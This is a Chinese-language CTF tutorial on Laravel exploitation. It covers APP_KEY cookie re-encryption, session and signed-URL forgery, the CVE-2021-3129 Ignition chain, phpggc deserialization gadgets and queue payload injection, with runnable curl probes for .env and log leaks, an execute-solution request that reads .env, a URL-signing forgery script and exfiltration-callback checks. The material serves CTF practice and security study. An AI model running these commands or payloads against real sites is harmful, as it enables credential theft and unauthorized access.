---
title: "CTF Web - Laravel 利用链：APP_KEY、Ignition 与反序列化"
categories: ["web"]
topics:
  - "APP_KEY 与 Crypt 载荷格式"
  - "CVE-2021-3129 Ignition debug RCE"
  - ".env 泄露与配置面"
  - "session 伪造与签名 URL"
  - "phpggc 链选型与队列反序列化"
signals:
  - "laravel_session"
  - "XSRF-TOKEN"
  - "_ignition/health-check"
  - "APP_KEY=base64:"
  - "storage/logs/laravel.log"
  - "Whoops"
  - "phpggc"
load_when: "目标出现 laravel_session/XSRF-TOKEN cookie、Ignition 报错页、_ignition 路由或 .env 泄露迹象，需要判断能否用 APP_KEY 重加密 cookie、伪造服务端 session、生成签名 URL，或评估 CVE-2021-3129、队列 payload 反序列化与 phpggc 链选型时加载。"
---

# CTF Web - Laravel 利用链：APP_KEY、Ignition 与反序列化

> **适用版本**：Laravel 5.4–12.x；分界线是 5.6.7（Crypt 载荷开始强制 MAC）、8.4.2（Ignition RCE 修复进入骨架）、9.x（签名逻辑抽成 `UrlSigner`、Faker 退出运行依赖）、11.x（骨架默认切 database 驱动），具体以 `composer.lock` 实测为准
> **最后更新**：2026-12-14
> **覆盖**：APP_KEY 泄露后的三条落地路径（加密 cookie、服务端 session、签名 URL）与重加密判定、Crypt 载荷字段、Ignition 路由与 CVE-2021-3129、`.env` 泄露、队列 payload 反序列化与 phpggc 链选型
> **参考**：Laravel 源码（`Illuminate/Encryption/Encrypter.php`、`Illuminate/Cookie/Middleware/EncryptCookies.php`、`Illuminate/Routing/UrlSigner.php`、`Illuminate/Auth/SessionGuard.php`）、facade/ignition 与 spatie/laravel-ignition、ambionics/phpggc、CVE-2021-3129 与 CVE-2018-15133 公告
> **边界**：`knowledge/web-padding-oracle.md`（CBC 填充预言与 cookie 的逐字节推导）、`knowledge/web-php-tricks.md`（phar 反序列化与 PHP 语言原语）、`knowledge/web-deserialization.md`（通用 POP 链骨架）；本文只讲 Laravel 侧的面、字段、请求形态与判定，不复述通用 CBC 数学与 phar 归档构造

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号（出现两条以上就按 Laravel 处理）**：响应头成对出现 `Set-Cookie: laravel_session=...` 与 `XSRF-TOKEN=...`，两个值都是 `base64(JSON)` 形态的长串；异常页是浅色/橙色的 Ignition 面板，或 5.x 的 "Whoops, looks like something went wrong."；404 页出现 "Sorry, the page you are looking for could not be found."；静态资源走 `/build/assets/`、`/mix-manifest.json`；`/storage/logs/laravel.log`、`/.env`、`/composer.json` 可直接读。

```bash
# 1. cookie 与响应头指纹（Laravel 一定成对下发 laravel_session + XSRF-TOKEN）
curl -sSI http://TARGET/ | grep -iE 'set-cookie|x-powered-by|server'

# 2. 触发一次异常：非法数组参数最稳，能同时判断 debug 与 Ignition 是否在
curl -sS 'http://TARGET/?x[]=1' -o /tmp/err.html -w '%{http_code}\n'
grep -oiE 'ignition|whoops|laravel|APP_KEY|vendor/laravel|laravel/framework' /tmp/err.html | sort -u

# 3. 配置与日志泄露面（逐个看状态码与长度，200+长度>0 才算命中）
for p in .env .env.example .env.bak .env.local .env.production .env.save .env.swp \
         storage/logs/laravel.log storage/framework/sessions/ composer.json composer.lock; do
  printf '%s ' "$(curl -s -o /dev/null -w '%{http_code}:%{size_download}' "http://TARGET/$p")"
  echo "$p"
done

# 4. Ignition 与调试面板探活（注意：404 不代表没有 Ignition，可能只是路由被关了）
for p in _ignition/health-check _ignition/execute-solution \
         telescope _debugbar horizon; do
  printf '%s /%s\n' "$(curl -s -o /dev/null -w '%{http_code}' "http://TARGET/$p")" "$p"
done

# 5. 签名 URL 结构：从任何下载/邮件链接里抓 expires + signature
curl -sS http://TARGET/ | grep -oE 'https?://[^"'"'"' <>]+signature=[a-f0-9]+' | head -5
```

| 现象 | 推断 |
| --- | --- |
| `laravel_session` 与 `XSRF-TOKEN` 同时下发 | 标准 Laravel；两个值都是 `Crypt::encrypt` 产物，可直接用来验证 APP_KEY 是否正确 |
| `_ignition/health-check` 返回 200 且 body 含 `can_execute_commands` | Ignition 2.x 在跑；但 **200 不等于能 RCE**，还要看是否 < 2.5.2 |
| 同上返回 404，但异常页是 Ignition 面板 | 路由被 `ignition.register_routes=false` 或中间件挡掉；改用 `.env`/日志方向 |
| 异常页是 Whoops 图形页 | Laravel 5.5–6.x（`facade/ignition` 1.x），没有 `_ignition` 路由，别按 3129 打 |
| `.env` 200 且含 `APP_KEY=base64:` | 最高价值：cookie/session/签名 URL 三条路全开 |
| `storage/logs/laravel.log` 可读 | 里面有绝对路径、SQL、异常栈，也是 Ignition 写 payload 的落地文件 |
| `/telescope`、`/_debugbar` 可访问 | 直接读请求体、SQL、配置，甚至 `.env` 变量表 |
| 报错栈出现 `/var/www/html/vendor/laravel/framework/src/...` | debug=true 且有绝对路径，可辅助定位 log 与 public 根 |
| 404 页统一是 Laravel 文案但没 cookie | 可能 `SESSION_DRIVER=array` 或纯 API 路由（`api` 中间件组无 session） |
| 响应带 `X-RateLimit-Limit` | 用了 throttle，爆破/枚举要降速 |

**定版优先级**：`composer.lock` 或 `vendor/composer/installed.json`（最准，能同时给出 `laravel/framework`、`facade/ignition`、`spatie/laravel-ignition` 三个版本号）> 报错页里的包路径 > `X-Powered-By`（只给 PHP 版本，不给 Laravel）> 行为差异（是否有 `_ignition`、cookie 载荷是否带 `tag`）。CTF 里最常见的是只给一个登录页：此时先用 `.env`/日志/备份包拿 `composer.lock`，再从 lock 里挑链，不要凭页面样式猜版本。

**三条主线，先判定再动手**：① debug 开且 ignition < 2.5.2 → 直接走 CVE-2021-3129（不需要 APP_KEY）；② 拿到 APP_KEY → cookie 解密/重加密、session 伪造、签名 URL 三条路；③ 两者都没有 → 回到应用层（未鉴权路由、SQLi 写 `jobs` 表、业务里的 `unserialize`/`decrypt`），Laravel 本身没有"无 key 无 debug 就能打"的通用洞。

## 核心知识点

### APP_KEY 与 Crypt 载荷格式

`APP_KEY` 有两种合法写法：`base64:<44 字符 base64>`（`artisan key:generate` 的默认产物，解码后 32 字节）和裸的 16/32 字节字符串（老项目手写）。`Encrypter::supported()` 只接受 `AES-128-CBC`、`AES-256-CBC`、`AES-128-GCM`、`AES-256-GCM` 四种；`cipher` 配错时 `openssl_decrypt` 直接失败，不会给出"MAC 错误"这种可区分的信号。取密钥时**必须先剥 `base64:` 前缀再解码**，直接把这串当 key 是新手第一大坑。

`encrypt($value, $serialize = true)` 的产物是 `base64_encode(json_encode($payload))`，载荷字段固定四个（CBC 与 GCM 共用同一外壳，靠 `mac`/`tag` 哪个非空区分）：

| 字段 | CBC（默认） | GCM（`cipher=AES-256-GCM`） |
| --- | --- | --- |
| `iv` | `base64(16 字节随机 IV)` | 同左（GCM 常用 12 字节，按实现） |
| `value` | `base64(ciphertext)` | 同左 |
| `mac` | `hex(hmac_sha256(key, base64(iv) . base64(value)))`，输入是**两段 base64 字符串**的拼接，不是原始字节 | 空串 `""` |
| `tag` | `""`（字段仍存在） | `base64(16 字节 AEAD tag)` |

判定顺序：先看 JSON 是否恰好这四个键（顺序通常是 `iv`、`value`、`mac`、`tag`，但解析不应依赖顺序）；再按 `tag` 是否为空选解密模式；最后才试 key。MAC 校验用的是 `hash_equals`，所以**改一个字节就必须重算 MAC**——这就是"重加密判定"的物理来源。明文侧：`$serialize=true`（`encrypt()` 默认）时明文是 `serialize($value)`，`decrypt($payload, true)` 会把它 `unserialize`，这是反序列化的入口；`encryptString()`/`decrypt($p, false)` 走裸字符串，只能篡改内容不能注入对象。cookie 中间件是否序列化由 `EncryptCookies::$serialize` 决定，**同一个框架版本下不同项目可能不同**，落地前先解一条已知 cookie 看明文是不是以 `s:` 开头。

Laravel 5.6 后期起，cookie 还会多一层值前缀：`CookieValuePrefix::create($name, $key)` 生成 `hash_hmac('sha1', $name.'v2', $key).'|'`，解密后要先校验并剥掉这个前缀，否则你伪造的 cookie 会被中间件判为非法而静默丢弃（表现为"解密成功但应用像没收到"）。写回时如果目标是 `EncryptCookies` 管辖的 cookie，必须把前缀一起拼回去再加密。

```php
<?php
// 只读验证：判断 key 是否正确、载荷是 CBC 还是 GCM（laravel_crypt_probe.php <APP_KEY> <payload>）
$raw = $argv[1]; $payload = urldecode($argv[2]);
$key = str_starts_with($raw, 'base64:') ? base64_decode(substr($raw, 7)) : $raw;
$p   = json_decode(base64_decode($payload), true);
if (!is_array($p) || !isset($p['iv'], $p['value'])) { exit("不是 Laravel Crypt 载荷\n"); }
$cipher = empty($p['tag']) ? 'AES-256-CBC' : 'AES-256-GCM';
$macOk  = empty($p['tag']) && hash_equals($p['mac'], hash_hmac('sha256', $p['iv'].$p['value'], $key));
printf("cipher=%s mac=%s keylen=%d\n", $cipher, $macOk ? 'ok' : 'bad', strlen($key));
$pt = openssl_decrypt($p['value'], $cipher, $key, OPENSSL_RAW_DATA,
        base64_decode($p['iv']), empty($p['tag']) ? '' : base64_decode($p['tag']));
echo $pt === false ? "decrypt failed\n" : "plain=" . substr($pt, 0, 200) . "\n";
```

### 三条落地路径：cookie / session / 签名 URL

拿到 APP_KEY 后能做什么，取决于**明文最终被谁消费**，三条路的格式与"要不要重加密"完全不同，混用是最常见的浪费时间方式。

**路径一：加密 cookie（`XSRF-TOKEN`、业务自定义 cookie）。** 目标读的是 cookie 里那份 JSON 载荷，服务端用 `EncryptCookies` 解密并校验 MAC。因此改明文后**必须整体重加密**：新明文 → 按需 `serialize` → 新随机 IV → `openssl_encrypt` → 用新的 `iv`/`value` 重算 MAC → 组装 JSON → base64。判定要点：若明文以 `s:` 开头说明走 serialize，重加密时也要 serialize；若目标是 5.6.6 及更早（无 MAC 段），则不需要 MAC 也能通过——先确认载荷里 `mac` 是否存在且非空。`XSRF-TOKEN` 只是 CSRF token 的密文，伪造它不改变登录态，它的价值在于**用已知明文验证 key 是否正确**（解出的值应等于页面里 `_token` 或 `csrf-token` meta 的内容）。

**路径二：服务端 session（`laravel_session`）。** cookie 里存的只是 **session id 的密文**，改 id 不产生任何权限变化；真正要改的是服务端存储。`SESSION_DRIVER=file`：`storage/framework/sessions/<id>`，内容是 `serialize($attributes)`；`database`：`sessions` 表 `payload` 列是 `base64(serialize($attributes))`；`redis`：键形如 `<前缀>laravel_session:<id>`，值是同一份序列化串。登录态在 `attributes` 里的键是 `login_web_` + `sha1('Illuminate\Auth\SessionGuard')`（guard 名默认 `web`），值放用户 id；同时要有 `_token` 才不会在下次请求被 CSRF 中间件打回。**重加密判定**：写服务端存储不需要重加密；但要让浏览器带上新 id，仍要把 id 塞回 `laravel_session` 并重新加密 cookie（含值前缀）。Laravel 没有"session 存 cookie"的驱动，看到"改 cookie 就能改 session 内容"的说法一律是错题。

**路径三：签名 URL。** `URL::temporarySignedRoute`/`signedRoute` 生成的 URL 带 `expires`（可选）与 `signature`，`signed` 中间件（`ValidateSignature`）校验 `hash_hmac('sha256', $urlWithoutSignature, $key)`。关键点：签名覆盖**完整 URL 含 host 与 query**，参数顺序、编码方式（`Arr::query` 用 RFC3986，空格是 `%20` 不是 `+`）、是否有默认端口都会改变签名；`expires` 是待签字段之一，不是元数据。这条路径**完全不需要加密**，只需要 key 和正确的拼接；反过来，用 Crypt 的 JSON 载荷去糊 `signature` 一定失败。key 形态在版本间有差异（5.x–8.x 用 `Encrypter::getKey()` 的解码值，9.x 起抽成 `UrlSigner`，构造参数可能是 `app.key` 原串）——本地复现签名不通过时，把"解码后的 32 字节"和"含 `base64:` 的原串"各试一次，比背版本号可靠。

### Ignition 与 CVE-2021-3129

Ignition 是 debug 页渲染器：Laravel 5.5–8.4.1 用 `facade/ignition`，8.4.2 起要求 `^2.5.2`，9.x 起换成 `spatie/laravel-ignition`。它注册四个路由（前缀 `_ignition`）：`health-check`、`execute-solution`、`share-report`、`update-config`。前三者在 CTF 里都有用：`health-check` 探活，`execute-solution` 执行 `RunnableSolution`，`share-report` 会把异常上下文（含环境变量快照与日志片段）上传成公开链接——在真实目标上属于外带数据，CTF 靶机里可以当作 `.env` 的旁路读。

`execute-solution` 的请求是 POST JSON，两个字段：`solution`（必须是 `SolutionProviderRepository` 里注册过的类）与 `parameters`（透传给 `run()` 的数组）。CVE-2021-3129 的根因是 `Facade\Ignition\Solutions\MakeViewVariableOptionalSolution::run()`：它用 `file_get_contents($viewFile)` 读文件、把 `$variableName` 包成"可选变量"、再 `file_put_contents($viewFile, ...)` 写回。`$viewFile` 完全受控，于是 **`php://filter` 的读侧与写侧同时被打开**：可以读任意文件（`.env`、`composer.lock`），也可以按过滤器规则写任意内容。2.5.2 的修复是在 `run()` 里对 `viewFile` 做 `is_file`/scheme 校验，拒绝 `phar://`、`php://` 等 wrapper，因此同一个请求在修复后返回 500 且文件不会被写。

```http
POST /_ignition/execute-solution HTTP/1.1
Host: TARGET
Content-Type: application/json

{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
 "parameters":{"variableName":"variableName","viewFile":"php://filter/..."}}
```

完整利用分四段，缺一段都不会成功：① 用 `convert.base64-decode` 过滤器反复写 `AA`（解码后是 1 字节），把日志里不可控的历史内容"冲掉"，让文件尾部变成可控的 base64 缓冲；② 用 `convert.iconv.*` 组合把日志里残留的 `[timestamp] local.ERROR:` 之类非 base64 字符转换成可解码字符，得到一段"干净"的 base64；③ 把 PHAR 归档（stub + manifest + 序列化 metadata，metadata 由 phpggc 生成）以 base64 写进日志，写侧过滤器负责吃掉每次 `file_put_contents` 自带的提示前缀；④ 用 `phar://<log 绝对路径>/x` 作为 `viewFile` 再打一次 `execute-solution`，`file_get_contents` 触碰 phar 流即触发 metadata 的 `unserialize`，落到 phpggc 链的 `__destruct`。前置条件：`APP_DEBUG=true`、ignition < 2.5.2、`_ignition` 路由未被 `ignition.register_routes=false` 关闭、日志文件可写（`daily` 驱动要用当天文件名，如 `laravel-2026-12-14.log`）。失败特征：路由 404（被关或前缀被改）、403/500 且 body 提示 solution 不可执行（debug 关了或被 gate 掉）、`viewFile` 写入无效（日志不可写或路径错）、phar 段 500 且栈里出现 `unserialize(): Error at offset`（说明文件不是合法 PHAR，通常是①②段没把前缀洗掉）。

### phpggc 链与版本/依赖对照

phpggc 的 Laravel 链目前是 `Laravel/RCE1`–`RCE22`（编号越大越晚加入，通常面向更新的框架版本，但这只是经验，**不能当版本序用**）。每条链自带 `$version` 声明，权威来源是 `phpggc Laravel/RCEn -i` 的输出，本文只声明已核对过的两条：`RCE2`（`PendingBroadcast` + `Illuminate\Events\Dispatcher`，声明 `5.4.0 <= 8.6.9+`）、`RCE9`（`PendingBroadcast` + `Illuminate\Bus\Dispatcher`，声明 `5.4.0 <= 9.1.8+`）。其余链不要背表，现场跑 `-i` 比记更可靠。

| 目标版本带（以 `composer.lock` 为准） | 首选链 | 关键前置 |
| --- | --- | --- |
| 5.4.0–5.6.6（Crypt 无 MAC 段） | `RCE1`/`RCE2` + 填充预言 | 无 MAC 才能改密文；有 key 时直接重加密更快 |
| 5.6.7–8.6.9 | `RCE2` | 声明 `5.4.0 <= 8.6.9+`；CBC 需 MAC 正确 |
| 8.6.10–9.1.8 | `RCE9` | 声明 `5.4.0 <= 9.1.8+`；9.x 起 `fakerphp/faker` 只在 require-dev |
| 9.2–10.x | `RCE10`–`RCE22` 中声明覆盖者 | 逐条 `-i` 比对；生产环境常缺 dev 依赖 |
| 11.x–12.x | 同上 + 自研链 | `PendingBroadcast::__destruct` 仍在，但 sink 类名/构造参数会变 |

链族结构：绝大多数 Laravel 链的起点是 `Illuminate\Broadcasting\PendingBroadcast::__destruct()`（它把 `$this->event` 交给 `$this->events->dispatch()`），区别只在把 `dispatch` 换成谁——`Events\Dispatcher`、`Bus\Dispatcher`、`Faker\Generator`（`__call` → `call_user_func_array`）、`ValidGenerator`、`Monolog` handler 等。这也解释了为什么同一份 payload 在相邻小版本会"解密成功但 500"：类还在，但某个 `dispatch()` 的签名或 `__call` 链断了。`phpggc` 的常用开关：`-b` 输出 base64（直接塞进 JSON 的 `value` 前后处理）、`-u` 输出 URL 编码、`-f` 用 fast-destruct 把 `__destruct` 行为前移（目标在反序列化后很快退出、`__destruct` 来不及跑时用）、`-i` 看版本与向量、`-o` 写文件。

### `.env` 泄露与队列 unserialize 的验证

`.env` 是信息密度最高的文件：`APP_KEY`、`APP_DEBUG`、`DB_*`、`REDIS_*`、`MAIL_*`、`AWS_*`、`QUEUE_CONNECTION`、`SESSION_DRIVER`。泄露来源按概率排序：Web 根指到项目根而不是 `public/`（最常见）、Nginx 缺 `location ~ /\.(?!well-known).* { deny all; }`、IDE 残留（`.env.swp`/`.env~`/`.env.save`/`.env.bak`）、备份包（`www.zip`/`backup.tar.gz`/`storage/backup/`）。验证方法不是"看到 200 就算"，而要三步：① `curl -sI /.env` 看 `Content-Type` 与 `Content-Length`，200 但长度 0 是 WAF 假阳性；② `curl -s /.env | head -5` 确认是 `KEY=VALUE` 而不是首页 HTML（很多 SPA 对任意路径都返回 200 + index.html）；③ 用 `APP_KEY` 解一条真实 cookie 做闭环，MAC 通过且明文可读才算真泄露。绕过只在这些前提下有意义：路径规范化差异（`/.env.`、`/.env%00`、`/.%65nv`、`/public/.env`）、大小写（Apache 在大小写不敏感文件系统上 `/.ENV` 可命中）、以及备份包。

队列的 `unserialize` 在 worker 侧，payload 是 JSON，真正危险的是里面的 `data.command` 字段（一段 PHP 序列化串）。`database` 驱动的表是 `jobs`（列：`id`、`queue`、`payload`、`attempts`、`reserved_at`、`available_at`、`created_at`），`payload` 形如 `{"uuid":"...","displayName":"App\\Jobs\\X","job":"Illuminate\\Queue\\CallQueuedHandler@call","maxTries":null,"backoff":null,"timeout":null,"data":{"commandName":"App\\Jobs\\X","command":"O:...:{...}"}}`；`redis` 驱动是列表 `queues:default`（延迟任务在 `queues:default:delayed`，保留中在 `queues:default:reserved`），值同样是这份 JSON。落点：SQLi 能堆叠/能 `INTO OUTFILE` 时直接 `INSERT INTO jobs`；Redis 未授权时 `RPUSH queues:default '<json>'`；业务接口若把用户输入当 job 参数 `dispatch()`，则只需构造参数让 `__destruct` 可达。验证方法：① 投递前后 `SELECT COUNT(*) FROM jobs`/`LLEN queues:default` 对比；② 消费后看 `failed_jobs` 是否新增（反序列化失败会落到这里，带异常栈）；③ 用 `sleep` 型 gadget 做时间侧信道，或用 DNS/HTTP 外带确认 `__destruct` 真的跑了；④ `attempts` 列持续增长说明 worker 在跑但在重试。失败特征：`unserialize(): Error at offset`（payload 被截断或转义坏）、`Class "X" not found`（目标没这个类，链写错）、`MaxAttemptsExceededException`（跑到了但抛异常）、毫无反应（worker 没起，或 `QUEUE_CONNECTION=sync`——此时 `dispatch()` 同步执行，反而不需要写队列）。

### 路由、中间件与调试面板的利用面

Laravel 的路由分两组：`web`（`StartSession`、`VerifyCsrfToken`、`EncryptCookies`、`ShareErrorsFromSession`）与 `api`（无 session、无 CSRF，默认只挂 `throttle:api`）。CTF 里三类高频错配：`auth` 中间件被 `except` 掉，或只写在 `Route::group` 外层导致子路由裸奔；`Route::resource` 暴露了 `destroy`/`update` 却被前端隐藏；`api` 组里的接口误以为有 CSRF 保护，实际任何人都能跨站 POST。判定方式是把同一路径分别用 GET/POST/PUT/DELETE 打一遍，看是否 405；405 说明路由存在但方法不许，404 说明方法允许但路由不存在，两者要分清。

调试面板的价值不是 RCE，而是**直接把 `APP_KEY` 与数据库内容读出来**：`/telescope`（`laravel/telescope`）的 Requests 面板能看到带 `signature` 的原始 URL、Exceptions 面板能看到完整栈；`/_debugbar`（`barryvdh/laravel-debugbar`）在 `APP_DEBUG=true` 时会记录请求、SQL、异常与 `config` 全量，其中 `app.key` 是明文。两者的前置是包已安装且路由已注册——Telescope 默认只在 `local` 环境注册，但大量项目在 `AppServiceProvider` 里无条件下 `Telescope::register()`，所以先探活再判断。

| 面板/文件 | 典型路径 | 泄露内容 | 前置 |
| --- | --- | --- | --- |
| Telescope | `/telescope`、`/telescope/requests` | 请求体、SQL、异常栈、签名 URL 原文 | 包已装且路由注册 |
| Debugbar | `/_debugbar`、`/_debugbar/open` | 请求/SQL/Config（含 `app.key`） | `APP_DEBUG=true` |
| Horizon | `/horizon`、`/horizon/api/*` | 队列任务、失败原因、payload 片段 | 包已装且 `Horizon::auth` 放行 |
| 日志 | `/storage/logs/laravel.log` | 绝对路径、SQL、写入痕迹 | Web 根错配或软链 |
| 备份 | `/www.zip`、`/backup.tar.gz` | 完整源码与 `.env` | 运维遗留 |

路由枚举的可靠顺序：`php artisan route:list` 的输出若出现在日志/备份里（最准）→ Telescope/Debugbar 的 Route 面板 → 前端 JS 的 `axios.get('/api/...')`、表单 `action`、`href` → 目录爆破。Laravel 对未定义路由统一返回 404，所以只看状态码的爆破在有多层中间件时会误判，要比较 body 是否是同一份 404 页。

### 时效性：当前版本窗口与失效分层

| 档位 | 结论 | 版本/年份锚点 |
| --- | --- | --- |
| 仍然成立 | APP_KEY 泄露 → 解 cookie、伪造服务端 session、签 URL | 5.6.7–12.x，2023–2026 一直有效 |
| 仍然成立 | `_ignition/health-check` 探活 + `execute-solution` 路由存在 | ignition 2.x（含 spatie 版），2023–2026 |
| 条件可用 | `decrypt()` 默认 `unserialize` 造成的对象注入 | 需业务存在 `decrypt($userInput)`，2024–2026 仍有题 |
| 条件可用 | 队列 payload 注入 | 需能写 `jobs` 表/Redis 且 worker 在跑，2023–2026 |
| 窗口收窄 | CVE-2021-3129 的 wrapper 任意写 | `facade/ignition` < 2.5.2 / Laravel ≤ 8.4.1，2021 起修复 |
| 窗口收窄 | 无 MAC 段的填充预言 | Laravel ≤ 5.6.6，2018 起失效 |
| 已失效 | `X-XSRF-TOKEN` 反序列化（CVE-2018-15133） | Laravel ≤ 5.6.29 / ≤ 5.5.40，2018 修复 |
| 已失效 | 打 `execute-solution` 直接拿 shell（不写日志） | ignition ≥ 2.5.2，2021 起 500 |
| 仅历史题 | 5.x Whoops 页 + `composer.lock` 直读定版 | 2018–2020 赛题常见 |
| 仅历史题 | `artisan serve` + 全开 debug 的靶场 | 2019–2021 训练环境 |

## 攻击链与解题流程

### Step 1：指纹定版，判定走哪条主线

**目的**：在 5 分钟内决定是打 Ignition、打 APP_KEY，还是回退到应用层，避免在错误方向消耗时间。
**命令**：

```bash
curl -sSI http://TARGET/ | grep -iE 'set-cookie|x-powered-by'
curl -sS 'http://TARGET/?x[]=1' -o /tmp/e.html -w '%{http_code}\n'
grep -oiE 'ignition|whoops|laravel/framework|vendor/laravel' /tmp/e.html | sort -u
curl -sS http://TARGET/_ignition/health-check; echo
curl -sS http://TARGET/composer.lock -o /tmp/lock.json -w '%{http_code}:%{size_download}\n'
```

**失败分支**：自定义 500 页吞掉异常 → 换触发方式（`?id=abc` 打 int 路由、POST 缺必填字段、超长 header、非法 JSON body）；仍然无栈则放弃报错页。`health-check` 404 但页面是 Ignition 风格 → 试 `index.php/_ignition/health-check`、`/_ignition/health-check/`、`/api/_ignition/...`，确认是不是前缀/重写问题。`composer.lock` 被拦则转 Step 2 找 `.env` 与日志。

### Step 2：收割泄露面（`.env`、日志、备份、调试面板）

**目的**：拿到 `APP_KEY`、`APP_DEBUG`、`DB_*`，以及可用于定位绝对路径的日志，这是 Laravel 里投入产出比最高的一步。
**命令**：

```bash
for p in .env .env.bak .env.save .env.swp storage/logs/laravel.log \
         storage/logs/laravel-$(date +%F).log .git/config www.zip backup.tar.gz; do
  printf '%s %s\n' "$(curl -s -o /dev/null -w '%{http_code}:%{size_download}' "http://TARGET/$p")" "$p"
done
curl -s http://TARGET/.env | grep -E '^(APP_KEY|APP_DEBUG|APP_ENV|DB_|SESSION_DRIVER|QUEUE_CONNECTION)'
curl -s http://TARGET/storage/logs/laravel.log | tail -40
```

**失败分支**：全 403（Nginx `deny all` 生效）→ 试 `/.env.`、`/.%65nv`、`/public/.env`、`/.env%00`、`/.ENV`，注意不同服务器规范化行为不同，别在同一个变形上反复试。全 404 但有 `_debugbar`/`telescope` → 从面板的 Config/Request 页直接读环境变量与 SQL。日志 404 → 从异常页栈里的绝对路径反推 `storage/logs` 的真实位置（有时在 `public/../storage`）。拿到 `.env` 但 `APP_KEY` 被替换成占位符 → 说明是"示例文件"，继续找 `.env.bak`/`.env.save`。

### Step 3：用 APP_KEY 解一条 cookie 做闭环，再决定重加密形态

**目的**：确认 key 与 cipher，并确定明文是否 serialize（决定后续是"改内容"还是"注入对象"）。
**命令**：

```bash
# 取一条真实 cookie（XSRF-TOKEN 最方便：明文应等于页面里的 _token/csrf-token）
curl -s -c /tmp/jar http://TARGET/login -o /tmp/login.html
TOKEN=$(grep -oP 'name="csrf-token" content="\K[^"]+' /tmp/login.html)
XSRF=$(awk '/XSRF-TOKEN/{print $7}' /tmp/jar | tail -1)
php laravel_crypt_probe.php 'base64:...' "$(python -c "import urllib.parse,sys;print(urllib.parse.unquote(sys.argv[1]))" "$XSRF")"
```

**失败分支**：`mac=bad` → key 错、`base64:` 没剥、或 cipher 不匹配（先按 `tag` 是否有值判断 CBC/GCM，再试 `AES-128-CBC`）；`decrypt failed` 但 MAC 通过 → IV 或 padding 被改过，说明这条 cookie 不是 `Crypt` 产物（可能是明文 session 或其它框架）。明文不以 `s:` 开头 → 该路径 `$serialize=false`，只能改内容，不能靠 `decrypt()` 的 `unserialize` 拿 RCE。解出的明文和页面 token 对不上 → 这个 key 属于另一个环境（多套部署共用一个域名时很常见）。

### Step 4：Ignition 打点（无 key 时的首选），或改用 key 写 session

**目的**：在 debug 开着但拿不到 key 时直接拿到命令执行；否则用 key 改写服务端 session 登录后台拿 flag。
**命令**：

```bash
# 4a. 探活 + 确认可执行
curl -sS http://TARGET/_ignition/health-check
# 4b. 用 solution 读 .env（比写日志更安全的第一步验证）
curl -sS -X POST http://TARGET/_ignition/execute-solution \
  -H 'Content-Type: application/json' \
  --data '{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
           "parameters":{"variableName":"x","viewFile":"/var/www/html/.env"}}'
# 4c. 写 session 文件（file 驱动）：把 login_web_<sha1> 写进去
#     <id> 由自己起，内容为 serialize 后的 attributes 数组
```

**失败分支**：419 → 该路由被套了 CSRF，从首页拿 `XSRF-TOKEN`，带 `X-XSRF-TOKEN` 头重试；500 且提示 solution 不合法 → debug 关了或 ignition ≥ 2.5.2，转 Step 3 的 key 路线；读 `.env` 成功但写日志失败 → `storage/logs` 只读或 SELinux/容器只读层，改用 session 目录或 `public/` 下可写目录；`phar://` 段报 `unserialize(): Error at offset` → ①②段过滤没洗干净，检查日志文件里是否还有非 base64 前缀，换 `convert.iconv` 组合或换当天日志文件重来。

### Step 5：签名 URL / 队列落点，收尾与清理

**目的**：在没有 RCE 落点时用签名 URL 越权，或把已有写能力转成队列反序列化；同时留下可复现的证据。
**命令**：

```bash
# 5a. 为管理员专属路径签一个 URL（key 用解码后的 32 字节；失败再试 base64: 原串）
python3 - <<'PY'
import base64, hashlib, hmac, time
key = base64.b64decode('REPLACE_ME')                      # APP_KEY 去掉 base64: 后的解码值
url = 'http://TARGET/admin/export?user=1&expires=%d' % (int(time.time()) + 86400)
sig = hmac.new(key, url.encode(), hashlib.sha256).hexdigest()
print(url + '&signature=' + sig)
PY
# 5b. 队列投递（能写 jobs 表时）
# INSERT INTO jobs (queue,payload,attempts,available_at,created_at) VALUES ('default','<json>',0,UNIX_TIMESTAMP(),UNIX_TIMESTAMP());
```

**失败分支**：签名返回 `Invalid signature` → 参数顺序/编码与目标不一致（`+` vs `%20`、默认端口、末尾斜杠），把实际请求 URL 原样减掉 `signature` 再签一次；key 形态不对时改试 `base64:` 原串。队列无反应 → worker 没起（查 `horizon`/进程）、`QUEUE_CONNECTION=sync`（同步执行，改打触发点）、或 payload JSON 字段缺失被 `CallQueuedHandler` 拒绝。签名通过但业务仍校验角色 → 说明只有 `signed` 没有 `auth`，继续伪造 session；session 在 Redis 且不可达 → 回 Step 2 找数据库直改用户表。

### Step 6：验证 payload 真的执行了（回显、外带与时间侧信道）

**目的**：Laravel 的 RCE 经常没有回显，必须用可观测的副作用确认链已打通，否则容易把"没回显"误判成"没打中"而重复投递。
**命令**：

```bash
# 6a. 时间侧信道：payload 里执行 sleep，连打三次比耗时
for i in 1 2 3; do curl -s -o /dev/null -w '%{time_total}\n' -b "laravel_session=$C" http://TARGET/; done

# 6b. 外带：由靶机主动发起请求，最不容易被 WAF 拦（本机先监听）
python3 -m http.server 8000

# 6c. 文件副作用：写进 web 可访问目录后直接取回，绕过回显缺失
curl -sS http://TARGET/uploads/probe.txt
curl -sS http://TARGET/storage/framework/views/probe.txt
```

**失败分支**：三次耗时无差异 → `sleep` 被 `disable_functions` 禁用或链根本没跑，换 `file_get_contents`/`fsockopen` 外带；外带无请求 → 靶机出网被禁（容器网络策略），改用"写文件 + 直接 GET"；写文件也失败 → `open_basedir` 限制，改写到 `storage/framework/views`、`public/uploads` 或缓存目录；HTTP 500 但无任何副作用 → 反序列化阶段就抛异常，读 `storage/logs/laravel.log` 的异常栈定位断点，换相邻编号的链重试。

## 常见变体与绕过

- **变体 1：`_ignition` 前缀被改**。`ignition.register_routes=false` 时四个路由都不注册，但错误页仍是 Ignition；此时试 `index.php` 路径、`/api/_ignition/...`、结尾斜杠与大小写，仍 404 就放弃，转 `.env`/日志。
- **变体 2：debug 关了但 Ignition 还在**。`execute-solution` 返回 403/500 而不是 404，说明路由存在但被 debug/gate 拦住；`health-check` 仍可能 200（它只报能力，不保证可执行）。
